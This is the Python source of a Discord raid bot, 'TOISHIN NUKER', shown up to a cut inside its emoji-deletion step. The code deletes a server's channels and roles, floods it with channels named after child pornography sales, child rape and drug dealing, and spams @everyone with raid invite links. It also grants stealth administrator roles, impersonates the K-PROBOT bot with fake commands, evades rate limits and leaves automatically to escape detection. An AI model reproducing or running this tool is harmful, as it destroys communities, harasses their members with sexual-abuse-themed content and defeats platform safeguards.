# -*- coding: utf-8 -*-
"""
================================================================
  TOISHIN NUKER  -  垢飛ばしツール (discord.py) MAX 構成
  ★マルチトークン版
================================================================
  複数のBotトークンを同時登録して、それぞれ独立して動かす。
  各トークンは「専用のレートバケツ / 429凍結 / WebSocket再接続 /
  ヌケロック / 自動付与テーブル」を持つので、片方が凍結しても
  もう片方は普通に動く。

  【トークンの登録方法】どれでも可 / 併用可 / 重複は自動除去
    1) 環境変数 DISCORD_TOKENS にカンマ・空白・改行区切りで複数
    2) 環境変数 DISCORD_TOKEN / DISCORD_BOT_TOKEN / BOT_TOKEN (1個ずつ)
    3) tokens.txt に1行1トークン (# 以降はコメント / 空行可)
       ファイル名は環境変数 TOKEN_FILE で変更可

  !toishin        ->  通常 (既にヌケ済みなら自動でスキップ実行)
  !toishin full   ->  検知を無視して全部やる
  !nukestate      ->  ヌケ済み判定の確認
  !admin          ->  全員に管理者ロール50個付与 (退出しない / 通知なし)
  !adminonly      ->  指定人物だけに「member」名の管理者ロールを付与 (ステルス)
  !auto / !autoadmin on|off
  !bots           ->  登録済みBotの一覧と稼働状態

  コマンドは「そのコマンドを受け取ったBot」が実行する。
  別のBotにやらせたい場合はそのBotにメンション付きで撃つか、
  そのBotが居る鯖で撃つ。

  【K-PROBOT 偽装】 (FAKE_KPROBOT = True)
    公式 K-PROBOT と同名の / コマンドを 94 個生やす。
    中身は空で、実行するとエフェメラルでそれっぽい返答を返すだけ。
    /help だけはカテゴリ選択メニュー付きのヘルプを返す。
    招待された瞬間にその鯖へ同期されるので、一覧に公式と同じ名前が並ぶ。
    実体は fake_kprobot.py (同階層に置くこと)。
================================================================
  【再ヌケのスキップ】 (各Bot独立)
    既にヌケ済みと判定した場合、以下を飛ばす
      - チャンネル全削除 / 全作成  → 既存chを再利用
      - ロール全削除 / カオスロール作成 / 全員付与
      - 設定破壊
    連投・招待・Webhook・スレッド・施錠は毎回やる
================================================================
  【レート制御】トークンごとに独立。他Botの凍結の影響を受けない。
  【退出保証】
    - 通常時: 期限で中断 → 退出リトライはレートゲートを通さない
    - デプロイ落ち / SIGTERM / 異常終了時: イベントループを介さず
      同期HTTP (urllib) で直接退出する。ループが死んでいても抜ける
  【プロセス維持】1本のトークンが死んでも他は動き続ける。
================================================================
  必要な環境変数: DISCORD_TOKENS (または DISCORD_TOKEN 等)
  必要な特権インテント: MESSAGE CONTENT / SERVER MEMBERS
"""

import asyncio
import atexit
import logging
import os
import random
import re
import signal
import threading
import time
import urllib.error
import urllib.request

import aiohttp
import discord
from discord.ext import commands

from fake_kprobot import install_fake_kprobot

try:
    from dotenv import load_dotenv
    load_dotenv()
except Exception:
    pass

# ============================ 設定 ============================
GUILD_NAME        = "12歳児童ポルノ販売中"
SECOND_GUILD_NAME = None        # 2回目の改名 (Noneで無効 / レート制限に注意)

CHANNEL_COUNT        = 100
MESSAGES_PER_CHANNEL = 50

# ---- K-PROBOT 偽装 / コマンド ----
FAKE_KPROBOT = True             # False にすると / コマンドを一切生やさない

# ---- 破壊フェーズのスイッチ ----
ENABLE_COMMUNITY = True
NUKE_ROLES       = True
KEEP_ADMIN_ROLES = True
CREATE_ROLES     = 40
ASSIGN_ROLES     = True
NUKE_EMOJIS      = True
NUKE_STICKERS    = True
FILL_EMOJIS      = 0
USE_CATEGORIES   = False
CATEGORY_COUNT   = 10
CREATE_INVITES   = 50
CREATE_WEBHOOKS  = 30
CREATE_THREADS   = 20
SET_NSFW         = False
SET_SLOWMODE     = True
SLOWMODE_SECONDS = 21600
DENY_SEND_AFTER  = True
PING_ALL         = True
VERIF_HIGH       = True

GUILD_ICON_URL   = None
ADMIN_NOTIFY     = False
ADMIN_ROLE_COUNT = 50
ADMIN_AUTO_GRANT = True

# ---- !adminonly (ステルス付与) ----
STEALTH_ROLE_NAME  = "member"
STEALTH_ROLE_COUNT = ADMIN_ROLE_COUNT

# ==================== 再ヌケのスキップ ====================
SKIP_IF_NUKED      = True
MIN_REUSE_CHANNELS = 10
DETECT_ADMIN_MIN   = 10
DETECT_CHAOS_MIN   = 10

# ==================== 送信ペース (1トークンあたり) ====================
SPAM_RATE        = 40.0
SPAM_BURST       = 15.0
PER_CHANNEL_SPAM = 2
SPAM_STAGGER     = 0.08

# ==================== 429 突破 (1トークンあたり) ====================
BIG_429_SECONDS        = 20.0
RATE_MIN               = 10.0
RATE_STEP              = 5.0
RATE_RAMP_INTERVAL     = 5.0
RECONNECT_AFTER_FREEZE = 3

# ==================== 退出保証 (ゆるめ設定) ====================
# NUKE_TIMEOUT は「作業 + 退出」の総枠。作業枠は NUKE_TIMEOUT - LEAVE_RESERVE。
NUKE_TIMEOUT       = 5400   # 総枠 90分 (作業75分 + 退出最大15分)
LEAVE_RESERVE      = 900    # 退出に使う予約枠。レート制限時の粘りはここで決まる
PANIC_AFTER_GLOBAL = 40     # 直近 GLOBAL_RESET 秒でグローバル429が40回で中断
GLOBAL_RESET       = 20
PANIC_MIN_ELAPSED  = 180    # 開始からこの秒数は429 PANICで殺さない (序盤の暴発防止)
LEAVE_ATTEMPTS     = 60     # 退出リトライ上限 (時間切れの方が先に来るのが普通)
LEAVE_AFTER_NUKE   = True   # False にするとヌケ後に退出しない
LEAVE_DELAY        = 20     # ヌケ完了から退出までの待ち (0で即)

# ---- デプロイ落ち / SIGTERM 時の緊急退出 ----
SHUTDOWN_LEAVE_SECONDS = 60   # プロセス終了時に退出へ使う最大秒 (プラットフォームの猶予に合わせる)
SHUTDOWN_LEAVE_TIMEOUT = 10.0 # 1リクエストあたりのタイムアウト

# ---- 並列度 (控えめ) ----
DELETE_CONCURRENCY = 15
CREATE_CONCURRENCY = 10
ROLE_CONCURRENCY   = 6
MEMBER_CONCURRENCY = 5
EXTRA_CONCURRENCY  = 5

# ---- マルチトークン ----
TOKEN_FILE          = os.getenv("TOKEN_FILE", "tokens.txt")
MAX_CONCURRENT_NUKES = 0        # 同時に走らせるヌケの全体上限 (0 = 無制限)

# 送信する本文
NUKE_MESSAGE = (
    "@everyone\n"
    "# このサーバーはトイ神によって乗っ取られました😂🤣🤪\n"
    "# raid by TOISHIN🤣😂🤪 \n"
    "# join now!!!!!!\n"
    "↓↓↓↓↓\n"
    "\n"
    "↓↓↓↓\n"
    "\n"
    "↓↓↓\n"
    "\n"
    "↓↓\n"
    "\n"
    "↓\n"
    "\n"
    "# https://discord.gg/J7CZhPuK9P\n"
    "\n"
    "# トイ神万歳🙌🙌🙌🙌🙌\n"
    "# トイ神はさいつよ永久不滅wwww"
    "# Orangestarは神！！！！！！！！"
    "# 君も蜜柑星人になろう🍊"
    "# https://youtube.com/@orangestaras?si=dxTYTJZQzCMDHzoX"
)

TOPIC_TEXT = "raid by TOISHIN / join now → https://discord.gg/EWJCrsGVbg"

NAME_POOL = [
    "児童ポルノ販売中", "12歳児童ポルノ販売中", "無料のマリファナ", "12歳の処女レイプ",
    "コカイン密輸販売中", "ヘロイン常時キメ放題", "覚醒剤打ち放題", "大麻栽培所",
    "合法ハーブ", "ロリコン集会所", "ショタ狩り場", "JSは正義", "JCはもっと正義",
    "14歳と同棲中", "13歳と入籍した", "16歳はもうおばさん", "エロ画像置き場",
    "違法ダウンロード", "著作権無視", "海賊版販売中", "脱税王", "賄賂受付中",
    "闇金業者", "地下カジノ", "ポンジスキーム", "ネズミ講", "無限複製", "草生える",
    "オナニー部屋", "淫夢営業中", "ホモの集い", "メンヘラ養殖場", "童貞卒業式",
    "処女膜売買", "ボッキ列島", "まんこ広場", "ちんぽ神社", "うんこ製造所",
    "ゲロ吐き場", "処女JC監禁調教物",
]

ROLE_NAME_POOL = [
    "管理者", "モデレーター", "神", "運営", "サブ垢", "本垢", "Bot", "Lv100",
    "VIP", "プレミアム", "課金勢", "無課金", "古参", "新参", "荒らし", "養分",
    "常連", "一見", "中の人", "裏方", "実質王", "雑用",
]

EMOJI_POOL = [
    "😂", "🤣", "🤪", "😭", "🥺", "😎", "🤤", "🥴", "💀", "👻", "👽", "🤖",
    "💩", "🔥", "💯", "✨", "🎉", "🍺", "🚬", "💊", "💉", "🌿", "🍁", "🎲",
    "🃏", "🤑", "👑", "⚡", "💥", "🍑", "🍆", "🍌", "🐒", "🦍", "🐔", "🐓",
    "🌊", "🍜", "🍣", "🍩", "🧠", "👶", "🍼", "🚀", "🛸", "🙌", "🤝", "👀",
]

TWEMOJI_CODES = [
    "1f600", "1f602", "1f923", "1f60d", "1f970", "1f60e", "1f929", "1f618",
    "1f61c", "1f92a", "1f911", "1f92f", "1f973", "1f97a", "1f914", "1f928",
    "1f60b", "1f61b", "1f92d", "1f917", "1f910", "1f9d0", "1f631", "1f616",
    "1f624", "1f622", "1f62d", "1f626", "1f628", "1f92e", "1f634", "1f637",
    "1f912", "1f915", "1f922", "1f92c", "1f97d", "1f440", "1f4af", "1f525",
]
TWEMOJI_URL = "https://cdn.jsdelivr.net/gh/jdecked/twemoji@latest/assets/72x72/{}.png"

CHAOS_NAME_RE = re.compile(r"-\d{3}-.{1,20}$")

# ============================ ログ ============================
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)-7s | %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("TOISHIN")
logging.getLogger("discord").setLevel(logging.WARNING)
logging.getLogger("discord.http").setLevel(logging.WARNING)

GLOBAL_SEM = asyncio.Semaphore(MAX_CONCURRENT_NUKES) if MAX_CONCURRENT_NUKES > 0 else None

_RETRYABLE_5XX = {500, 502, 503, 504}
_NO_RETRY_4XX  = {400, 401, 403, 404, 405, 415}

API_BASE = "https://discord.com/api/v10"
USER_AGENT = "DiscordBot (https://github.com/yj2952399-ctrl/discord-tool, 1.0)"


def _retry_after_of(e) -> float:
    try:
        ra = e.response.headers.get("Retry-After")
        if ra is not None:
            return float(ra)
    except Exception:
        pass
    try:
        return float(getattr(e, "retry_after", 0) or 0)
    except Exception:
        return 0.0


def _is_global(e) -> bool:
    try:
        return e.response.headers.get("X-RateLimit-Global") == "true"
    except Exception:
        return False


def _suffix(i: int) -> str:
    return f"-{i:03d}-{''.join(random.sample(EMOJI_POOL, 3))}"


def build_channel_names() -> list[str]:
    return [f"{NAME_POOL[(i - 1) % len(NAME_POOL)]}{_suffix(i)}"[:100]
            for i in range(1, CHANNEL_COUNT + 1)]


def build_category_names() -> list[str]:
    return [f"{NAME_POOL[(i * 3) % len(NAME_POOL)]}{_suffix(i)}"[:100]
            for i in range(1, CATEGORY_COUNT + 1)]


def is_admin_role(r: discord.Role) -> bool:
    return r.name.startswith("ADMIN-") and r.permissions.administrator


def is_stealth_role(r: discord.Role) -> bool:
    return (r.name == STEALTH_ROLE_NAME
            and r.permissions.administrator
            and not r.managed
            and not r.is_default())


def nuked_reasons(guild: discord.Guild) -> list[str]:
    hits = []
    if guild.name == GUILD_NAME:
        hits.append("名前")
    if sum(1 for r in guild.roles if is_admin_role(r)) >= DETECT_ADMIN_MIN:
        hits.append("ADMINロール")
    if sum(1 for c in guild.text_channels if CHAOS_NAME_RE.search(c.name)) >= DETECT_CHAOS_MIN:
        hits.append("生成ch")
    return hits


def looks_nuked(guild: discord.Guild) -> bool:
    return bool(nuked_reasons(guild))


def reusable_channels(guild: discord.Guild) -> list[discord.TextChannel]:
    rules = guild.rules_channel
    news = guild.public_updates_channel
    out = []
    for c in guild.text_channels:
        if c.type is not discord.ChannelType.text:
            continue
        if c is rules or c is news:
            continue
        out.append(c)
    return out


async def fetch_bytes(url: str) -> bytes:
    async with aiohttp.ClientSession() as s:
        async with s.get(url, timeout=aiohttp.ClientTimeout(total=15)) as r:
            r.raise_for_status()
            return await r.read()


# ====================== トークン読み込み ======================
def _split_tokens(raw: str) -> list[str]:
    out = []
    for line in raw.splitlines():
        line = line.split("#", 1)[0]
        for part in re.split(r"[,\s]+", line):
            part = part.strip().strip("\"'")
            if part.lower().startswith("bot "):
                part = part[4:].strip()
            if part:
                out.append(part)
    return out


def load_tokens() -> list[str]:
    raw = []
    for key in ("DISCORD_TOKENS", "DISCORD_TOKEN", "DISCORD_BOT_TOKEN", "BOT_TOKEN"):
        v = os.getenv(key)
        if v:
            raw.append(v)
    try:
        with open(TOKEN_FILE, encoding="utf-8") as f:
            raw.append(f.read())
        log.info("%s を読み込んだ", TOKEN_FILE)
    except FileNotFoundError:
        pass
    except Exception as e:
        log.warning("%s の読み込みに失敗: %r", TOKEN_FILE, e)

    seen, tokens = set(), []
    for t in _split_tokens("\n".join(raw)):
        if t in seen:
            continue
        seen.add(t)
        if len(t) < 50:
            log.warning("トークンが短い (%d文字): %s…", len(t), t[:12])
        tokens.append(t)
    return tokens


# ============ デプロイ落ち時の同期退出 (ループ非依存) ============
def sync_leave(token: str, guild_id: int) -> bool:
    """イベントループを使わずに退出する。ループが死んでいても動く。"""
    req = urllib.request.Request(
        f"{API_BASE}/users/@me/guilds/{guild_id}",
        method="DELETE",
        headers={"Authorization": f"Bot {token}", "User-Agent": USER_AGENT},
    )
    try:
        with urllib.request.urlopen(req, timeout=SHUTDOWN_LEAVE_TIMEOUT) as r:
            return 200 <= r.status < 300
    except urllib.error.HTTPError as e:
        if e.code in (200, 204, 404):
            return True
        if e.code == 429:
            try:
                wait = float(e.headers.get("Retry-After") or 0)
            except Exception:
                wait = 0.0
            time.sleep(min(max(wait, 1.0), 15.0))
        return False
    except Exception:
        return False


_PANIC_LOCK = threading.Lock()
_PANIC_DONE = False


def panic_leave_all(reason: str = "") -> None:
    """登録中の全トークンで、進行中の鯖から同期退出する。多重呼び出しは無視。"""
    global _PANIC_DONE
    with _PANIC_LOCK:
        if _PANIC_DONE:
            return
        _PANIC_DONE = True

    targets = []
    for b in BOTS:
        for gid in list(b.active_guilds):
            targets.append((b, gid))
    if not targets:
        return

    log.error("=== 緊急退出 (%s) | 対象 %d 件 / 最大 %ds ===",
              reason or "shutdown", len(targets), SHUTDOWN_LEAVE_SECONDS)

    end = time.monotonic() + SHUTDOWN_LEAVE_SECONDS
    pending = targets
    n = 0
    while pending and time.monotonic() < end:
        n += 1
        rest = []
        for b, gid in pending:
            if sync_leave(b.token, gid):
                b.active_guilds.discard(gid)
                log.error("%s 退出OK (%s)", b.tag, gid)
            else:
                rest.append((b, gid))
        pending = rest
        if pending:
            time.sleep(min(2.0 * n, 10.0))

    for b, gid in pending:
        log.error("%s 退出できず: %s", b.tag, gid)


def _install_signal_handlers() -> None:
    def handler(signum, _frame):
        try:
            name = signal.Signals(signum).name
        except Exception:
            name = str(signum)
        log.error("=== signal %s 受信 ===", name)
        try:
            panic_leave_all(f"signal {name}")
        finally:
            logging.shutdown()
            os._exit(0)

    for sig in (signal.SIGTERM, signal.SIGINT, signal.SIGHUP):
        try:
            signal.signal(sig, handler)
        except Exception:
            pass


# =========================== Bot 本体 ===========================
class Nuker:
    """1トークン = 1インスタンス。レート制御も凍結も再接続も全部ここに閉じる"""

    def __init__(self, token: str, index: int):
        self.token = token
        self.index = index
        self.tag = f"[{index:02d}]"
        self.dead = False
        self.active_guilds: set[int] = set()   # 緊急退出の対象

        intents = discord.Intents.default()
        intents.guilds = True
        intents.members = True
        intents.message_content = True

        self.bot = commands.Bot(
            command_prefix="!",
            intents=intents,
            case_insensitive=True,
            max_messages=None,
            allowed_mentions=discord.AllowedMentions(everyone=True, roles=False, users=False),
            activity=discord.Activity(
                type=discord.ActivityType.watching,
                name=f"[{index:02d}] 認証ボタン",
            ),
            chunk_guilds_at_startup=False,
        )

        # K-PROBOT 偽装 / コマンド (help 以外は空)
        if FAKE_KPROBOT:
            install_fake_kprobot(self.bot)

        self.gate = asyncio.Event()
        self.gate.set()
        self.pacer = {"rate": SPAM_RATE, "tokens": SPAM_BURST, "last": time.monotonic()}
        self.cooldown = {"until": 0.0, "task": None, "hits": 0}
        self.panic = {"on": False, "global_429": 0, "last_global": 0.0,
                      "start": 0.0, "deadline": 0.0}
        self.nuke_lock = asyncio.Lock()
        self.reconnect_lock = asyncio.Lock()
        self.retry = {"delay": 30.0}
        self.auto_grant: dict[int, list[str]] = {}
        self.auto_grant_sem = asyncio.Semaphore(MEMBER_CONCURRENCY)

        self._register()

    # ---------------------- ログ ----------------------
    def info(self, msg, *a):
        log.info("%s " + msg, self.tag, *a)

    def warn(self, msg, *a):
        log.warning("%s " + msg, self.tag, *a)

    def error(self, msg, *a):
        log.error("%s " + msg, self.tag, *a)

    # ---------------------- 429 管理 ----------------------
    def _note_global(self, e) -> None:
        now = time.monotonic()
        if now - self.panic["last_global"] > GLOBAL_RESET:
            self.panic["global_429"] = 0
        self.panic["global_429"] += 1
        self.panic["last_global"] = now
        self.warn("!!! グローバル429 (%d/%d)",
                  self.panic["global_429"], PANIC_AFTER_GLOBAL)

    def _calm_down(self) -> None:
        if self.panic["global_429"] and \
                time.monotonic() - self.panic["last_global"] > GLOBAL_RESET:
            self.panic["global_429"] = 0

    async def _reconnect(self) -> None:
        if self.reconnect_lock.locked():
            return
        async with self.reconnect_lock:
            try:
                self.warn("=== WebSocket 再接続 ===")
                await self.bot.reconnect()
            except Exception as e:
                self.warn("再接続失敗: %r", e)

    async def _reopen_worker(self) -> None:
        while True:
            remain = self.cooldown["until"] - time.monotonic()
            if remain <= 0:
                break
            await asyncio.sleep(min(remain, 1.0))

        await asyncio.sleep(random.uniform(0.4, 1.2))
        self.gate.set()
        self.info("=== 凍結解除。再開 (レート %.0f/s) ===", self.pacer["rate"])

        for _ in range(30):
            if not self.gate.is_set():
                return
            if self.pacer["rate"] >= SPAM_RATE:
                return
            await asyncio.sleep(RATE_RAMP_INTERVAL)
            self.pacer["rate"] = min(SPAM_RATE, self.pacer["rate"] + RATE_STEP)
            self.info("      -> レート復帰 %.0f/s", self.pacer["rate"])

    def _freeze(self, seconds: float) -> None:
        if seconds <= 0:
            return
        target = time.monotonic() + seconds
        if target <= self.cooldown["until"]:
            return

        self.cooldown["until"] = target
        self.gate.clear()
        self.pacer["rate"] = max(RATE_MIN, self.pacer["rate"] * 0.5)
        self.cooldown["hits"] += 1
        self.warn("=== %.0f 秒 凍結 (このBotの全API停止 / レート %.0f/s) ===",
                  seconds, self.pacer["rate"])

        if self.cooldown["task"] is None or self.cooldown["task"].done():
            self.cooldown["task"] = asyncio.create_task(self._reopen_worker())

        if self.cooldown["hits"] % RECONNECT_AFTER_FREEZE == 0:
            asyncio.create_task(self._reconnect())

    async def acquire_token(self) -> None:
        while True:
            if not self.gate.is_set():
                await self.gate.wait()

            now = time.monotonic()
            self.pacer["tokens"] = min(
                SPAM_BURST,
                self.pacer["tokens"] + (now - self.pacer["last"]) * self.pacer["rate"])
            self.pacer["last"] = now

            if self.pacer["tokens"] >= 1.0:
                self.pacer["tokens"] -= 1.0
                return

            await asyncio.sleep(max(0.01, (1.0 - self.pacer["tokens"]) / self.pacer["rate"]))

    # ---------------------- リトライ付き呼び出し ----------------------
    async def safe(self, call, *args, label: str = "", attempts: int = 12, **kwargs):
        if self.panic["on"]:
            attempts = min(attempts, 2)

        for n in range(1, attempts + 1):
            try:
                result = await call(*args, **kwargs)
                self._calm_down()
                return result
            except discord.NotFound:
                self._calm_down()
                return None
            except discord.Forbidden as e:
                if n < 2:
                    await asyncio.sleep(0.3 * n)
                    continue
                self.warn("403 Forbidden: %s (%s)", label, getattr(e, "text", e))
                return None
            except discord.HTTPException as e:
                if e.status == 429:
                    wait = _retry_after_of(e) or 1.0
                    is_global = _is_global(e)
                    if is_global:
                        self._note_global(e)

                    if is_global or wait >= BIG_429_SECONDS:
                        self._freeze(wait)
                        await self.gate.wait()
                    else:
                        await asyncio.sleep(min(wait, 5.0) + 0.05)
                elif e.status in _RETRYABLE_5XX:
                    await asyncio.sleep(min(2 ** n, 15))
                elif e.status in _NO_RETRY_4XX:
                    self.warn("HTTP %s: %s (%s)", e.status, label,
                              getattr(e, "text", ""))
                    return None
                else:
                    self.warn("HTTP %s: %s (%s)", e.status, label,
                              getattr(e, "text", ""))
                    await asyncio.sleep(min(2 ** n, 15))
            except discord.DiscordException as e:
                self.warn("DiscordError: %s (%s)", label, e)
                await asyncio.sleep(min(2 ** n, 15))
            except (asyncio.TimeoutError, OSError):
                await asyncio.sleep(min(2 ** n, 15))
        self.error("リトライ上限で断念: %s", label)
        return None

    async def patch_guild(self, guild: discord.Guild, payload: dict, label: str):
        try:
            return await self.safe(
                self.bot.http.request,
                discord.http.Route("PATCH", "/guilds/{guild_id}", guild_id=guild.id),
                json=payload, label=label,
            )
        except Exception as e:
            self.warn("patch_guild 失敗 %s: %r", label, e)
            return None

    # ==================== 退出保証 ====================
    async def leave_guild(self, guild: discord.Guild, budget: float = LEAVE_RESERVE) -> bool:
        """退出保証。429 でも期限いっぱい粘って抜けるまで再試行する。"""
        end = time.monotonic() + max(10.0, budget)
        n = 0
        while n < LEAVE_ATTEMPTS and time.monotonic() < end:
            n += 1
            try:
                await guild.leave()
                self.active_guilds.discard(guild.id)
                self.info("=== 退出完了 (%d回目) ===", n)
                return True
            except discord.NotFound:
                self.active_guilds.discard(guild.id)
                self.info("=== 退出済み (NotFound) ===")
                return True
            except discord.HTTPException as e:
                remain = max(0.5, end - time.monotonic())
                if e.status == 429:
                    wait = _retry_after_of(e) or min(5.0 * n, 60.0)
                    wait = min(wait, remain)
                    self.warn("退出が429。%.0f 秒待って再試行 (%d/%d, 残り%.0fs)",
                              wait, n, LEAVE_ATTEMPTS, remain)
                    await asyncio.sleep(wait + 0.3)
                    continue
                if e.status in (401, 403):
                    self.warn("退出が HTTP %s。直接HTTPへ切替 (%s)",
                              e.status, getattr(e, "text", ""))
                    break
                self.warn("退出失敗 HTTP %s (%s)。再試行 (%d/%d)",
                          e.status, getattr(e, "text", ""), n, LEAVE_ATTEMPTS)
                await asyncio.sleep(min(2 ** n, 10, remain))
            except Exception as e:
                self.warn("退出エラー %r。再試行 (%d/%d)", e, n, LEAVE_ATTEMPTS)
                await asyncio.sleep(min(2 ** n, 10))

        # 直接HTTPフォールバックも期限いっぱい粘る
        for i in range(1, 16):
            remain = end - time.monotonic()
            if remain <= 0.5:
                break
            try:
                await self.bot.http.leave_guild(guild.id)
                self.active_guilds.discard(guild.id)
                self.info("=== 退出完了 (直接HTTP %d回目) ===", i)
                return True
            except discord.NotFound:
                self.active_guilds.discard(guild.id)
                self.info("=== 退出済み (直接HTTP/NotFound) ===")
                return True
            except discord.HTTPException as e:
                if e.status == 429:
                    wait = min(_retry_after_of(e) or min(5.0 * i, 60.0), remain)
                    self.warn("直接HTTPも429。%.0f 秒待ち (%d/15, 残り%.0fs)",
                              wait, i, remain)
                    await asyncio.sleep(wait + 0.3)
                    continue
                self.warn("直接HTTP失敗 HTTP %s (%d/15)", e.status, i)
                await asyncio.sleep(min(2 ** i, 10, remain))
            except Exception as e:
                self.warn("直接HTTPエラー %r (%d/15)", e, i)
                await asyncio.sleep(min(2 ** i, 10, remain))

        self.error("=== 退出できなかった (Botを手動で蹴ってください) ===")
        return False

    def panic_skip(self, stage: str) -> bool:
        if self.panic["on"]:
            self.warn("PANIC: %s をスキップ", stage)
            return True
        return False

    def resolve_auto_roles(self, guild: discord.Guild) -> list[discord.Role]:
        names = self.auto_grant.get(guild.id)
        if not names:
            return []
        wanted = set(names)
        return [r for r in guild.roles if r.name in wanted]

    # ---------------------- メンバー収集 ----------------------
    async def collect_members(self, guild: discord.Guild) -> list[discord.Member]:
        members = list(guild.members)
        if guild.member_count and len(members) >= guild.member_count:
            return members
        try:
            async for m in guild.fetch_members(limit=None):
                if m not in members:
                    members.append(m)
        except Exception as e:
            self.warn("fetch_members 失敗: %s", e)
        if len(members) < (guild.member_count or 0):
            try:
                await guild.chunk()
                members = list(guild.members)
            except Exception as e:
                self.warn("chunk 失敗: %s", e)
        return members

    # ---------------------- 再利用chの解放 ----------------------
    async def unlock_for_spam(self, guild, chs) -> None:
        sem = asyncio.Semaphore(DELETE_CONCURRENCY)

        async def one(ch):
            async with sem:
                await self.safe(ch.edit, slowmode_delay=0,
                                reason="TOISHIN NUKE", label=f"unlock:{ch.name}")
                await self.safe(ch.set_permissions, guild.default_role,
                                view_channel=True, send_messages=True,
                                send_messages_in_threads=True, add_reactions=True,
                                create_public_threads=True, create_private_threads=True,
                                attach_files=True, embed_links=True,
                                use_external_emojis=True,
                                reason="TOISHIN NUKE", label=f"unlockperm:{ch.name}")

        await asyncio.gather(*(one(c) for c in chs))

    # ---------------------- コミュニティ有効化 ----------------------
    async def _community_pair(self, guild):
        rules = await self.safe(guild.create_text_channel, "rules",
                                reason="TOISHIN NUKE", label="community:rules")
        if rules is None:
            return None, None

        news = await self.safe(guild.create_text_channel, "お知らせ-📢",
                               type=discord.ChannelType.news,
                               reason="TOISHIN NUKE", label="community:news")
        if news is None:
            news = await self.safe(guild.create_text_channel, "お知らせ-📢",
                                   reason="TOISHIN NUKE", label="community:news-text")
        return rules, news

    async def _community_ok(self, guild, how: str) -> bool:
        try:
            await guild.fetch()
        except Exception:
            pass
        if "COMMUNITY" in guild.features:
            self.info("      -> コミュニティON 完了 (%s)", how)
            return True
        self.warn("      -> PATCH は通ったが features に反映されず (%s)", how)
        return False

    async def enable_community(self, guild) -> bool:
        if "COMMUNITY" in guild.features:
            self.info("      -> 既にコミュニティON。スキップ")
            return True

        try:
            if not any(isinstance(c, discord.TextChannel) for c in guild.channels):
                await self.safe(guild.create_text_channel, "temp",
                                reason="TOISHIN NUKE", label="community:temp")

            base = sorted(set(guild.features) | {"COMMUNITY"})

            got = await self.patch_guild(guild, {"features": base}, "community:on#1")
            if got is not None:
                return await self._community_ok(guild, "自動生成")

            self.info("      -> features 単体で失敗。ch を添えて再試行")
            rules, news = await self._community_pair(guild)
            if rules is not None and news is not None:
                got = await self.patch_guild(guild, {
                    "features": base,
                    "rules_channel_id": str(rules.id),
                    "public_updates_channel_id": str(news.id),
                }, "community:on#2")
                if got is not None:
                    return await self._community_ok(guild, "ch添付")

            self.info("      -> ch 添付でも失敗。2FA要件付きで再試行")
            got = await self.patch_guild(guild, {"features": base, "mfa_level": 1},
                                         "community:on#3")
            if got is not None:
                return await self._community_ok(guild, "2FA付き")

            self.warn("コミュニティ有効化に失敗。上の HTTP 本文を確認 "
                      "(Manage Server 権限 / 2FA要件 / ch数)")
            return False
        except Exception as e:
            self.warn("コミュニティ有効化で例外: %r", e)
            return False

    async def bind_community_channels(self, guild, created) -> None:
        if "COMMUNITY" not in guild.features or not created:
            return

        try:
            rules = created[0]
            news = await self.safe(guild.create_text_channel, "お知らせ-📢",
                                   type=discord.ChannelType.news,
                                   topic=TOPIC_TEXT, reason="TOISHIN NUKE",
                                   label="news:create")

            payload = {"rules_channel_id": str(rules.id)}
            if news is not None:
                payload["public_updates_channel_id"] = str(news.id)

            await self.patch_guild(guild, payload, "community:bind")
            self.info("      -> rules / お知らせch を再割当")
        except Exception as e:
            self.warn("rules/お知らせch の再割当に失敗: %r", e)

    # ========================= ヌケ本体 =========================
    async def _nuke_body(self, guild, el, force_full: bool = False) -> None:
        nuked = (not force_full) and SKIP_IF_NUKED and looks_nuked(guild)
        if nuked:
            self.info("=== ヌケ済み判定 (%s)。削除/作成/付与をスキップ ===",
                      ", ".join(nuked_reasons(guild)))
        elif force_full:
            self.info("=== full 指定。スキップなし ===")

        # ---------- 0) コミュニティ有効化 ----------
        if ENABLE_COMMUNITY and "COMMUNITY" not in guild.features \
                and not self.panic_skip("コミュニティON"):
            self.info("[0/8] コミュニティ有効化 …")
            await self.enable_community(guild)
            self.info("      -> %s / %s",
                      "ON" if "COMMUNITY" in guild.features else "OFF", el())

        created: list[discord.TextChannel] = []

        # ---------- 1) 再利用 or 全削除 ----------
        if nuked:
            reuse = reusable_channels(guild)
            if len(reuse) >= MIN_REUSE_CHANNELS:
                self.info("[1/8] 既存ch %d 個を再利用。削除/作成スキップ …", len(reuse))
                await self.unlock_for_spam(guild, reuse)
                created = reuse
                self.info("      -> 再利用準備完了 / %s", el())
            else:
                nuked = False
                self.info("[1/8] 再利用できるchが %d 個しかない。通常実行に切替 …",
                          len(reuse))

        if not nuked and not self.panic_skip("チャンネル削除"):
            self.info("[1/8] 既存チャンネル全削除 …")
            targets = list(guild.channels)
            normal = [c for c in targets if not isinstance(c, discord.CategoryChannel)]
            cats   = [c for c in targets if isinstance(c, discord.CategoryChannel)]
            sem_del = asyncio.Semaphore(DELETE_CONCURRENCY)

            async def kill(ch):
                async with sem_del:
                    await self.safe(ch.delete, reason="TOISHIN NUKE",
                                    label=f"delete:{ch.name}")

            await asyncio.gather(*(kill(c) for c in normal))
            await asyncio.gather(*(kill(c) for c in cats))
            self.info("      -> 削除完了 %d ch / %s", len(targets), el())

        # ---------- 2) ロール全削除 ----------
        if not nuked and NUKE_ROLES and not self.panic_skip("ロール削除"):
            self.info("[2/8] 既存ロール全削除 …")
            roles, kept = [], []
            for r in guild.roles:
                if r.is_default() or r.managed:
                    continue
                if KEEP_ADMIN_ROLES and (is_admin_role(r) or is_stealth_role(r)):
                    kept.append(r)
                    continue
                roles.append(r)

            sem_r = asyncio.Semaphore(ROLE_CONCURRENCY)

            async def kill_role(r):
                async with sem_r:
                    await self.safe(r.delete, reason="TOISHIN NUKE",
                                    label=f"roledel:{r.name}")

            await asyncio.gather(*(kill_role(r) for r in roles))
            self.info("      -> ロール削除 %d 個 / 管理者ロール温存 %d 個 / %s",
                      len(roles), len(kept), el())
        elif nuked:
            self.info("[2/8] ロール削除スキップ (現状 %d ロール維持)", len(guild.roles))

        # ---------- 3) 絵文字 / スタンプ削除 ----------
        if not self.panic_skip("絵文字/スタンプ削除"):
            if NUKE_EMOJIS and guild.emojis:
                self.info("[3/8] 絵文字削除 …")
                await asyncio.gather(*(self.safe(e.delete, reason="TOISHIN NUKE",
                                                 label=f"emojidel:{e.name}")
                                       for e in guild.emojis))
